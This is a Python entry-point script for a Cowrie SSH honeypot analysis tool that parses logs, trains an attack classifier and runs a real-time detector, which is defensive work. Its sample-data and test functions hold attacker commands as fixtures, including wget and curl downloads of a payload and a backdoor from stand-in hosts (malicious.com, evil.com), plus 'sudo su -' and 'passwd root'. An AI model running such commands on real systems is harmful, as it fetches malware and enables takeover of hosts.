#!/usr/bin/env python3
"""
Main Entry Point for Cowrie SSH Honeypot Log Analysis System
Provides menu-driven interface for all system components.
"""

import os
import sys
import time
from pathlib import Path
import logging
from typing import Optional

# Import project modules
from log_parser import CowrieLogParser
from dataset_builder import CowrieDatasetBuilder
from ml_model import AttackClassifier
from realtime_detector import RealTimeDetector

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

class CowrieAnalysisSystem:
    """Main system coordinator for Cowrie log analysis."""
    
    def __init__(self):
        self.log_path = "/home/honeypot/honeypot/var/log/cowrie/cowrie.json"
        self.db_path = "cowrie_logs.db"
        self.model_path = "attack_classifier.pkl"
        
        # Components
        self.parser = CowrieLogParser(self.db_path)
        self.builder = CowrieDatasetBuilder(self.db_path)
        self.classifier = AttackClassifier(self.model_path)
        self.detector = RealTimeDetector(self.log_path)
    
    def show_banner(self):
        """Display system banner."""
        banner = """
╔══════════════════════════════════════════════════════════════╗
║                                                              ║
║   🛡️  COWRIE SSH HONEYPOT LOG ANALYSIS SYSTEM  🛡️            ║
║                                                              ║
║   Advanced ML-powered attack detection and monitoring        ║
║                                                              ║
╚══════════════════════════════════════════════════════════════╝
        """
        print(banner)
    
    def show_menu(self):
        """Display main menu."""
        menu = """
┌─────────────────────────────────────────────────────────────┐
│                        MAIN MENU                            │
├─────────────────────────────────────────────────────────────┤
│  1. 📄 Parse Logs                                          │
│  2. 🔧 Build ML Dataset                                    │
│  3. 🤖 Train ML Model                                      │
│  4. 🚨 Run Real-Time Detector                             │
│  5. 📊 Launch Dashboard                                    │
│  6. 🧪 Test Pipeline with Sample Data                     │
│  7. 📋 System Status                                       │
│  8. 🔧 Settings                                            │
│  9. ❌ Exit                                               │
└─────────────────────────────────────────────────────────────┘
        """
        print(menu)
    
    def parse_logs(self):
        """Parse Cowrie logs."""
        print("\n🔄 Parsing Cowrie logs...")
        
        # Check if log file exists
        if not Path(self.log_path).exists():
            print(f"⚠️  Log file not found: {self.log_path}")
            
            choice = input("Create sample data for testing? (y/n): ").lower()
            if choice == 'y':
                self.create_sample_data()
                self.log_path = "sample_cowrie.json"
            else:
                print("❌ Cannot proceed without log file.")
                return
        
        # Parse logs
        df = self.parser.parse_log_file(self.log_path)
        
        if not df.empty:
            # Save to CSV
            self.parser.save_to_csv(df)
            
            # Save to database
            self.parser.save_to_database(df)
            
            print(f"✅ Successfully parsed {len(df)} log entries")
            print(f"   📊 Columns found: {len(df.columns)}")
            print(f"   💾 Saved to: cowrie_dataset.csv and {self.db_path}")
        else:
            print("❌ No valid log entries found")
        
        input("\nPress Enter to continue...")
    
    def build_dataset(self):
        """Build ML dataset."""
        print("\n🔧 Building ML dataset...")
        
        try:
            dataset, features = self.builder.build_dataset()
            
            if not dataset.empty:
                print(f"✅ Dataset built successfully!")
                print(f"   📊 Shape: {dataset.shape}")
                print(f"   🎯 Selected features: {len(features)}")
                print(f"   💾 Saved to: ml_dataset.csv")
                
                # Show attack distribution
                if 'attack_type' in dataset.columns:
                    attack_counts = dataset['attack_type'].value_counts()
                    print(f"\n🎯 Attack type distribution:")
                    for attack_type, count in attack_counts.items():
                        print(f"   {attack_type}: {count}")
            else:
                print("❌ Failed to build dataset")
        
        except Exception as e:
            print(f"❌ Error building dataset: {e}")
        
        input("\nPress Enter to continue...")
    
    def train_model(self):
        """Train ML model."""
        print("\n🤖 Training ML model...")
        
        try:
            results = self.classifier.train_model()
            
            if results:
                print(f"✅ Model training completed!")
                print(f"   🎯 Accuracy: {results['accuracy']:.4f}")
                print(f"   📊 CV Score: {results['cv_mean']:.4f} (±{results['cv_std']*2:.4f})")
                print(f"   💾 Model saved to: {self.model_path}")
                
                # Show top features
                if 'feature_importance' in results:
                    print(f"\n🔍 Top 5 most important features:")
                    top_features = results['feature_importance'].head(5)
                    for _, row in top_features.iterrows():
                        print(f"   {row['feature']}: {row['importance']:.4f}")
            else:
                print("❌ Model training failed")
        
        except Exception as e:
            print(f"❌ Error training model: {e}")
        
        input("\nPress Enter to continue...")
    
    def run_realtime_detector(self):
        """Run real-time detection."""
        print("\n🚨 Starting real-time attack detection...")
        
        # Check if model exists
        if not Path(self.model_path).exists():
            print("⚠️  No trained model found. Training model first...")
            self.train_model()
        
        try:
            # Start detector in interactive mode
            self.detector.run_interactive()
        
        except KeyboardInterrupt:
            print("\n⏹️  Real-time detection stopped by user")
        except Exception as e:
            print(f"❌ Error running real-time detector: {e}")
        
        input("\nPress Enter to continue...")
    
    def launch_dashboard(self):
        """Launch Streamlit dashboard."""
        print("\n📊 Launching Streamlit dashboard...")
        
        print("🚀 To launch the dashboard, run this command in a separate terminal:")
        print("   streamlit run dashboard.py")
        print("\n📱 The dashboard will be available at http://localhost:8501")
        print("💡 Make sure you have streamlit installed: python -m pip install streamlit")
        
        input("\nPress Enter to continue...")
    
    def test_pipeline(self):
        """Test the complete pipeline with sample data."""
        print("\n🧪 Testing complete pipeline with sample data...")
        
        try:
            # Step 1: Create sample data
            print("1️⃣ Creating sample data...")
            self.create_sample_data()
            self.log_path = "sample_cowrie.json"
            
            # Step 2: Parse logs
            print("2️⃣ Parsing sample logs...")
            df = self.parser.parse_log_file(self.log_path)
            if not df.empty:
                self.parser.save_to_csv(df)
                self.parser.save_to_database(df)
                print(f"   ✅ Parsed {len(df)} entries")
            
            # Step 3: Build dataset
            print("3️⃣ Building ML dataset...")
            dataset, features = self.builder.build_dataset()
            if not dataset.empty:
                print(f"   ✅ Dataset: {dataset.shape}, Features: {len(features)}")
            
            # Step 4: Train model
            print("4️⃣ Training ML model...")
            results = self.classifier.train_model()
            if results:
                print(f"   ✅ Model accuracy: {results['accuracy']:.4f}")
            
            # Step 5: Test prediction
            print("5️⃣ Testing attack prediction...")
            sample_attack = {
                'timestamp': '2024-01-15T10:30:45Z',
                'eventid': 'cowrie.command.input',
                'src_ip': '192.168.1.100',
                'username': 'root',
                'input': 'wget http://malicious.com/payload.sh',
                'command': 'wget'
            }
            
            prediction = self.classifier.predict_attack_type(sample_attack)
            print(f"   ✅ Sample prediction: {prediction['attack_type']} "
                  f"(confidence: {prediction['confidence']:.3f})")
            
            print(f"\n🎉 Pipeline test completed successfully!")
        
        except Exception as e:
            print(f"❌ Pipeline test failed: {e}")
        
        input("\nPress Enter to continue...")
    
    def show_status(self):
        """Show system status."""
        print("\n📋 System Status")
        print("=" * 50)
        
        # Check files
        files_status = {
            "Log file": self.log_path,
            "Database": self.db_path,
            "ML Model": self.model_path,
            "CSV Dataset": "cowrie_dataset.csv",
            "ML Dataset": "ml_dataset.csv"
        }
        
        for name, path in files_status.items():
            exists = "✅" if Path(path).exists() else "❌"
            size = ""
            if Path(path).exists():
                size_bytes = Path(path).stat().st_size
                if size_bytes > 1024*1024:
                    size = f" ({size_bytes/(1024*1024):.1f} MB)"
                elif size_bytes > 1024:
                    size = f" ({size_bytes/1024:.1f} KB)"
                else:
                    size = f" ({size_bytes} bytes)"
            
            print(f"{exists} {name}: {path}{size}")
        
        # Database stats
        if Path(self.db_path).exists():
            try:
                import sqlite3
                conn = sqlite3.connect(self.db_path)
                cursor = conn.cursor()
                
                cursor.execute("SELECT COUNT(*) FROM cowrie_logs")
                log_count = cursor.fetchone()[0]
                
                cursor.execute("SELECT COUNT(*) FROM classified_attacks")
                attack_count = cursor.fetchone()[0]
                
                conn.close()
                
                print(f"\n📊 Database Statistics:")
                print(f"   Total logs: {log_count}")
                print(f"   Classified attacks: {attack_count}")
                
            except Exception as e:
                print(f"   ❌ Database error: {e}")
        
        # Model info
        if Path(self.model_path).exists():
            try:
                import joblib
                model_data = joblib.load(self.model_path)
                features = len(model_data.get('feature_columns', []))
                print(f"\n🤖 ML Model Info:")
                print(f"   Features: {features}")
                print(f"   Model type: {type(model_data['model']).__name__}")
                
            except Exception as e:
                print(f"   ❌ Model error: {e}")
        
        input("\nPress Enter to continue...")
    
    def settings(self):
        """Manage system settings."""
        print("\n🔧 System Settings")
        print("=" * 30)
        
        print(f"Current log path: {self.log_path}")
        print(f"Current DB path: {self.db_path}")
        print(f"Current model path: {self.model_path}")
        
        print("\n1. Change log file path")
        print("2. Change database path")
        print("3. Reset to defaults")
        print("4. Back to main menu")
        
        choice = input("\nSelect option: ").strip()
        
        if choice == '1':
            new_path = input(f"Enter new log path [{self.log_path}]: ").strip()
            if new_path:
                self.log_path = new_path
                self.detector.log_path = new_path
                print(f"✅ Log path updated to: {new_path}")
        
        elif choice == '2':
            new_path = input(f"Enter new database path [{self.db_path}]: ").strip()
            if new_path:
                self.db_path = new_path
                self.parser.db_path = new_path
                self.builder.db_path = new_path
                print(f"✅ Database path updated to: {new_path}")
        
        elif choice == '3':
            self.log_path = "/home/honeypot/honeypot/var/log/cowrie/cowrie.json"
            self.db_path = "cowrie_logs.db"
            self.model_path = "attack_classifier.pkl"
            print("✅ Settings reset to defaults")
        
        input("\nPress Enter to continue...")
    
    def create_sample_data(self):
        """Create sample data for testing."""
        import json
        from datetime import datetime, timedelta
        
        sample_logs = [
            # Brute force attacks
            {"timestamp": "2024-01-15T10:30:45.123456Z", "eventid": "cowrie.login.failed", 
             "src_ip": "192.168.1.100", "src_port": 45678, "dst_port": 22, 
             "session": "session1", "username": "root", "password": "123456", "protocol": "ssh"},
            
            {"timestamp": "2024-01-15T10:31:45.123456Z", "eventid": "cowrie.login.failed", 
             "src_ip": "192.168.1.100", "src_port": 45679, "dst_port": 22, 
             "session": "session2", "username": "admin", "password": "password", "protocol": "ssh"},
            
            # Successful login leading to commands
            {"timestamp": "2024-01-15T10:32:12.456789Z", "eventid": "cowrie.login.success", 
             "src_ip": "192.168.1.101", "src_port": 45680, "dst_port": 22, 
             "session": "session3", "username": "user", "password": "user123", "protocol": "ssh"},
            
            # Reconnaissance commands
            {"timestamp": "2024-01-15T10:32:45.789012Z", "eventid": "cowrie.command.input", 
             "src_ip": "192.168.1.101", "session": "session3", "input": "ls -la", "command": "ls"},
            
            {"timestamp": "2024-01-15T10:33:15.012345Z", "eventid": "cowrie.command.input", 
             "src_ip": "192.168.1.101", "session": "session3", "input": "uname -a", "command": "uname"},
            
            {"timestamp": "2024-01-15T10:33:45.345678Z", "eventid": "cowrie.command.input", 
             "src_ip": "192.168.1.101", "session": "session3", "input": "ps aux", "command": "ps"},
            
            # Malware injection
            {"timestamp": "2024-01-15T10:34:15.678901Z", "eventid": "cowrie.command.input", 
             "src_ip": "192.168.1.102", "session": "session4", 
             "input": "wget http://malicious.com/payload.sh", "command": "wget"},
            
            {"timestamp": "2024-01-15T10:34:45.901234Z", "eventid": "cowrie.command.input", 
             "src_ip": "192.168.1.102", "session": "session4", 
             "input": "curl -o /tmp/backdoor http://evil.com/backdoor", "command": "curl"},
            
            # Privilege escalation
            {"timestamp": "2024-01-15T10:35:15.234567Z", "eventid": "cowrie.command.input", 
             "src_ip": "192.168.1.103", "session": "session5", 
             "input": "sudo su -", "command": "sudo"},
             
            {"timestamp": "2024-01-15T10:35:45.567890Z", "eventid": "cowrie.command.input", 
             "src_ip": "192.168.1.103", "session": "session5", 
             "input": "passwd root", "command": "passwd"},
        ]
        
        # Write sample data
        with open("sample_cowrie.json", 'w') as f:
            for log in sample_logs:
                f.write(json.dumps(log) + '\n')
        
        print("✅ Sample data created: sample_cowrie.json")
    
    def run(self):
        """Run the main application loop."""
        self.show_banner()
        
        while True:
            try:
                self.show_menu()
                choice = input("\nSelect option (1-9): ").strip()
                
                if choice == '1':
                    self.parse_logs()
                elif choice == '2':
                    self.build_dataset()
                elif choice == '3':
                    self.train_model()
                elif choice == '4':
                    self.run_realtime_detector()
                elif choice == '5':
                    self.launch_dashboard()
                elif choice == '6':
                    self.test_pipeline()
                elif choice == '7':
                    self.show_status()
                elif choice == '8':
                    self.settings()
                elif choice == '9':
                    print("\n👋 Thank you for using Cowrie Analysis System!")
                    break
                else:
                    print("❌ Invalid option. Please select 1-9.")
                    time.sleep(1)
            
            except KeyboardInterrupt:
                print("\n\n👋 Goodbye!")
                break
            except Exception as e:
                print(f"\n❌ Unexpected error: {e}")
                input("Press Enter to continue...")

def main():
    """Main entry point."""
    try:
        system = CowrieAnalysisSystem()
        system.run()
    except Exception as e:
        print(f"System initialization error: {e}")
        sys.exit(1)

if __name__ == "__main__":
	main()
